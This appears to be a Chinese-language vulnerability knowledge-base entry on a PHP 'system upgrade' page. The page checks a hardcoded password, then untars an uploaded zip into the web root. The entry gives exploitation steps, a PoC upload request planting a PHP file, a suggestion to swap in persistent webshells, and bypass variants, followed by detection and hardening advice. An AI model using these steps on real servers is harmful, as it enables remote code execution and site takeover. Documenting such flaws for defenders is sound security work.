---
id: web-generic-file-upload-system-upgrade-hardcoded-password-zip-tar-chmod-webshell
title: 系统升级接口硬编码口令 + 上传 ZIP 原地 tar 解压并 chmod PHP：拿到源码里的升级口令即可上传 webshell
type: scenario
domain: web
path: web/generic/file-upload
technique: system-upgrade-hardcoded-password-zip-extract-chmod-webshell
tags:
- web
- php
- file-upload
- zip
- tar
- webshell
- rce
- hardcoded-password
- upgrade
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-11'
verification:
  verified_by: V1060
  verified_at: '2026-12-11T02:50:08+08:00'
  notes: 已对照原文与全部17张图片核对；上传copy为upgrade.zip、tar解压、chmod命令与原文一致；系统名称版本未披露，affected_versions留空；修正了超出原文的无需登录表述
url: /docs/web/generic/file-upload/web-generic-file-upload-system-upgrade-hardcoded-password-zip-tar-chmod-webshell/
draft: false
kb_aliases:
- 升级口令硬编码
- system_upgrade.php 上传
- upgrade.zip tar 解压
- chmod +x 升级包
- 升级包 getshell
---

## 一句话结论

系统的“系统升级”页面把升级口令硬编码在源码里（如 `masterpassword == "aaaaaa"`），通过口令后上传的文件被原样复制为 `upgrade.zip` 并 `exec("tar xvf upgrade.zip")` 在当前（Web 根）目录解压、随后对升级目录下各子目录的 `*.php` 批量执行 `chmod +x`；因此任何拿到源码/口令的人上传一个含 `1.php` 的压缩包，即可在站点根得到可执行 PHP 并直接访问。

## 原理

- **口令只做硬编码比较**：`system_upgrade.php` 以 `$_POST["masterpassword"]` 与字面量比较（原文为 `aaaaaa`），无复杂度、无会话/角色校验，口令直接写在可分发源码里，任何拿到代码的人（源码泄露、备份文件、外包交付、同产品多客户部署）都能得到口令。
- **上传文件不受扩展名校验，直接落成 zip**：`$_FILES["filename"]["tmp_name"]` 被 `copy()` 到当前目录 `./upgrade.zip`，不做后缀、内容或签名校验。
- **解压发生在 Web 根**：`exec("tar xvf upgrade.zip")`（tar 失败时回退 `unzip -o upgrade.zip`）把包内任意路径/任意后缀文件解到当前工作目录——升级脚本本身就在站点根，因此 `1.php` 直接落在 Web 可访问目录。
- **chmod 扩大可执行面**：脚本对 `/usr/local/<app>/*.php`、`/inc/*.php`、`/ajax/*.php`、`/PHPExcel/*.php` 批量 `chmod +x`，说明部署模型按 PHP-FPM/CGI 执行，落地的 PHP 无需再处理权限即可被解析。
- **为什么成立**：升级功能把“能提供升级口令”当作唯一信任边界，而口令是硬编码常量；包内文件既无清单也无签名，解压目录又与 Web 根重合，三者叠加即任意 PHP 上传。

## 触发条件

- 系统暴露“系统升级”入口（原文为 `system_upgrade.php`，仅要求 POST 升级口令；原文流程与源码片段中未见会话/角色校验）。
- 升级口令为源码中的硬编码值，攻击者可通过源码泄露/备份/同产品部署获得，或按弱口令字典猜测。
- Web 进程对站点根可写，`tar`/`unzip` 可用，站点根下的 `.php` 可被 Web 服务器解析执行。
- 服务端未对升级包做签名/文件清单校验。

## 利用步骤

1. 访问升级页，确认存在“升级口令 + 文件上传”表单。
2. 从源码或泄露物中读出硬编码口令（原文为 `aaaaaa`）。
3. 本地构造压缩包：包根放 `1.php`，内容为 `<?php phpinfo(); ?>`，打包为 `upgrade.zip`。
4. 向 `system_upgrade.php?action=up` 发送 multipart 请求：`masterpassword=aaaaaa`，文件字段名 `filename` 传该 zip。
5. 服务端 `copy` 为 `./upgrade.zip` → `tar xvf` 解压 → `rm upgrade.zip` → `chmod +x`；脚本回显“升级成功”。
6. 访问 `http://target/1.php`，phpinfo 正常输出即 getshell；把内容换成一句话/冰蝎/哥斯拉马即可持续控制。

## PoC

```text
# 1.php
<?php phpinfo(); ?>

# 打包
zip upgrade.zip 1.php

# 上传（字段名以源码为准）
POST /system_upgrade.php?action=up HTTP/1.1
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="masterpassword"

aaaaaa
------x
Content-Disposition: form-data; name="filename"; filename="upgrade.zip"
Content-Type: application/zip

<upgrade.zip 二进制>
------x--

# 验证
GET /1.php
```

## 变体与关联

- 变体：口令可能写在配置文件、前端 JS 或安装脚本中，不一定在入口文件里；也可能为空值或可用 `masterpassword[]=` 数组绕过比较（视 PHP 版本与比较方式）。
- 变体：解压命令从 `tar xvf` 换成 `unzip -o`、`ZipArchive::extractTo` 时链不变；若解压目录不在 Web 根，可结合 Zip Slip（条目名 `../`）把文件写到 Web 目录。
- 关联：[[web-generic-file-upload-lylme-update-zip-extract-rce]]（后台更新 copy+zipExtract 解压到站点根）、[[web-generic-file-upload-oklite-update-zip-unmatched-move-root-webshell]]（升级包未匹配文件默认移到站点根）、[[web-generic-file-upload-thinkphp-admin-upload-unzip-webshell]]（上传 + 任意解压两端点组合）。
- 差异：本条不需要登录态，信任边界是“硬编码升级口令”；且解压后额外执行 `chmod +x`，直接把权限问题也一并消掉。

## 检测与防御

- 升级包必须做签名校验与文件清单白名单，拒绝清单外的任何文件（尤其脚本后缀）。
- 升级口令不得硬编码；升级功能要求管理员会话 + 二次认证，并限制来源 IP。
- 解压到非 Web 可执行目录，由升级器按清单逐项安装；禁止在站点根原地解压。
- 检测：升级接口在短时间内收到上传并伴随站点根新增 `.php`；`upgrade.zip` 的写入/删除记录；Web 进程执行 `tar xvf`、`chmod +x *.php` 的命令审计。
